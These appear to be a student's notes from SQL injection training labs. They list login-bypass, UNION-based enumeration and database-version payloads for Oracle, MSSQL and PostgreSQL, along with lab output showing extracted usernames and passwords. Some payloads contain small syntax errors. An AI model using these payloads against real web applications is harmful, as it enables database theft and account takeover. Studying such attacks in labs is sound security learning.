 SQL  Structured Query Language
* SQL lets you access and manipulate databases. 
* it is a domain specific language used in programming and designed for managing data 

* Retrieveing hidden data
* '-- it is a comment indicator in sql

* to display all the query in the web page '+OR+1=1--

* Subverting application logics
* login
* administrator'--

* union command
* 'UNION SELECT NULL, NULL--(SQL)
* 'UNION SELECT NULL, NULL#(MICROSOFT)
* 'UNION SELECT@@version, null# (microsoft database)

* oracle database
* '+UNION+SELECT+'abc','def'+FROM+dual--
* Use the following payload to display the database version:

* '+UNION+SELECT+BANNER,+NULL+FROM+v$version--


* to retrive the list of tables in the database

* '+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--


* -----------------------------------------------------------------------------


* '+UNION+SELECT+version(),NULL--  (Postgre SQL)


* ' UNION SELECT column_name, NULL FROM information_schema.columns WHERE tables_name ='users_gjqwau'--

* users_gjqwau ------> users 

* user name ---> username_jdtinr
* password -----> password_zpffev

* ' UNION SELECT username_jdtinr, password_zpffev FROM users_gjqwau--

* this out puts ----> 
* carlos
* x2o13814vijgy7z7fs64
* administrator

* ----------------------------------------------------------------------------------------

* for microsoft sql

* 'UNION SELECT table_name, NULL, FROM all_tables--
* USERS_UWQDHD

* 'UNION SELECT column_name, NULL, FROM all_tables_columns WHERE table_name = 'USERS_UWQDHD'

* USERNAME_ITTCYI
* PASSWORD_CCBSSX

* 'UNION SELECT USERNAME_ITTCYI, PASSWORD_CCBSSX FROM USERS_UWQDHD--

* administrator
* sni69aaoz919z81chiy1
* carlos
* eu6uleqd7iiafjrozv4d
* wiener
* 2ne4l3wtsam0e0uk4bfc

* -----------------------------------
* '
* internal server error


* ' order by 1--   there is a hidden column
* ' order by 2--   this alligns the content alphabeticlly indicating there are 2 column

* ' UNION SELECT NULL, 'abc'--

* displays abc

* ' UNION SELECT NULL, username from users--

* this displays usernames
* carlos
* administrator

* ' UNION SELECT NULL, passwords from users--

* this displays password 
* 9y5b29psbhozd2rqt95c

* BUT THE QUERY IS TO GET THE USER NAME AND PASSWORD IN THE SAME COLUMN
* FOR WHICH WE NEED TO USE STRINGS (ACCESS THE CHEAT SHEET)
*  THERE ARE MULTIPLE KINDS OF STRINGS 
* MICROSOFT 
* ORACLE 
* POSTGRESQL
* MYSQL

* SO TO FIND WHICH STRING TO USE WE NEED TO FIND THE VERSION OF THE DATABASE
* ' UNION SELECT NULL, @@version--  (THIS IS FOR MICROSOFT WHICH GAVE A INTERNAL ERROR IN THIS CASE)

* ' UNION SELECT NULL, version()--  (this is POSTgreSQL this worked)
* it gave an output of---
* PostgreSQL 12.13 (Ubuntu 12.13-0ubuntu0.20.04.1) on x86_64-pc-linux-gnu, compiled by gcc (Ubuntu 9.4.0-1ubuntu1~20.04.1) 9.4.0, 64-bit
* which means it is a POSTgreSQL database version

* SO NOW WE CAN USE POSTgreSQL's string

* ' UNION SELECT NULL, username || password from users--

* this will display the username and password in the same column like this 
* administrator9y5b29psbhozd2rqt95c

* we are not able to diffrentiate username and password so....

* ' UNION SELECT NULL, username || '*' || password from users--

* by adding these charecter we can give spaces like this
* wiener*te5b5aed9fc4e0upc3rc
* carlos*7x2t0i0u1ek2fcwtbu3i
* administrator*9y5b29psbhozd2rqt95c

* the main query was to find the login credentials of administrator and login into the account, so now we can login to the account of administrator.